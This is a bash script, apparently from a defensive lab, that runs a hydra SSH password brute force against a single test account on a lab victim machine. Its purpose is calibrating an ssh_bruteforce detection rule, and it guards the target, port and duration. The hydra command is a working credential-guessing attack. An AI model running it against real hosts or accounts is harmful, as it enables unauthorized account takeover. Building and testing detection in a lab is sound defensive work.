#!/usr/bin/env bash
# SSH brute force from the Attacker against the lab Victim's test user, for
# threshold calibration of the ssh_bruteforce rule.
#
# Runs hydra against the single test account `ptyxtest` on port 22, with the
# committed lab wordlist. The real password is planted at entry 200 of that
# wordlist (spec R6/A3), so the live acceptance can show the Defender's block
# landing BEFORE hydra reaches it. Bounded by the wordlist (finite) and by a
# `timeout`. One attacker, real source IP: what the per-IP rule is built for.
#
# Only ever `ptyxtest`, never a real account, never port 2222 (the agent's
# channel, which takes publickey from the Defender only).
#
# Usage:
#   ./ssh_bruteforce.sh [--target IP] [--port N] [--user NAME]
#                       [--wordlist FILE] [--tasks N] [--duration SEC]
#
#   --target    lab Victim IP        (default 192.168.56.20)
#   --port      SSH port             (default 22)
#   --user      account to test      (default ptyxtest)
#   --wordlist  password list        (default wordlists/ssh_small.txt)
#   --tasks     hydra parallel tasks (-t, default 4)
#   --duration  seconds to run       (default 60)
#
# Example calibration runs (spec R7):
#   ./ssh_bruteforce.sh --tasks 1 --duration 60     # slowest pace
#   ./ssh_bruteforce.sh --tasks 4 --duration 60     # a normal pace

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=common.sh
source "$HERE/common.sh"

TARGET="$LAB_VICTIM_DEFAULT"
PORT=22
USER_NAME="ptyxtest"
WORDLIST="$HERE/wordlists/ssh_small.txt"
TASKS=4
DURATION=60

while [[ $# -gt 0 ]]; do
    case "$1" in
        --target)   req2 "$@"; TARGET="$2"; shift 2 ;;
        --port)     req2 "$@"; PORT="$2"; shift 2 ;;
        --user)     req2 "$@"; USER_NAME="$2"; shift 2 ;;
        --wordlist) req2 "$@"; WORDLIST="$2"; shift 2 ;;
        --tasks)    req2 "$@"; TASKS="$2"; shift 2 ;;
        --duration) req2 "$@"; DURATION="$2"; shift 2 ;;
        -h|--help)  grep '^#' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
        *) die "unknown option '$1' (try --help)" ;;
    esac
done

require_cmd hydra
lab_guard "$TARGET"

[[ "$USER_NAME" == "ptyxtest" ]] || warn "user is '$USER_NAME', not the ptyxtest lab account - continuing."
require_int "--port" "$PORT" 1 65535
PORT=$(( 10#$PORT ))                            # canonical decimal, so "02222" cannot slip past the guard
(( PORT != 2222 )) || die "port 2222 is the agent's block channel, never a brute-force target."
[[ -r "$WORDLIST" ]] || die "wordlist '$WORDLIST' not found or unreadable."
require_int "--tasks" "$TASKS" 1 16
require_int "--duration" "$DURATION" 1 86400

info "SSH brute force: $USER_NAME@$TARGET:$PORT, hydra -t ${TASKS}, <= ${DURATION}s, wordlist $(wc -l < "$WORDLIST") entries"
# -I: ignore a ./hydra.restore left by an earlier killed run; with it hydra waits
# 10 s before starting, so the manifest t_start would be early (3B known issue K11).
timeout "$DURATION" hydra -I -l "$USER_NAME" -P "$WORDLIST" -t "$TASKS" -s "$PORT" "$TARGET" ssh || true

info "done. Capture is on the Defender; see scripts/attacks/capture.sh."
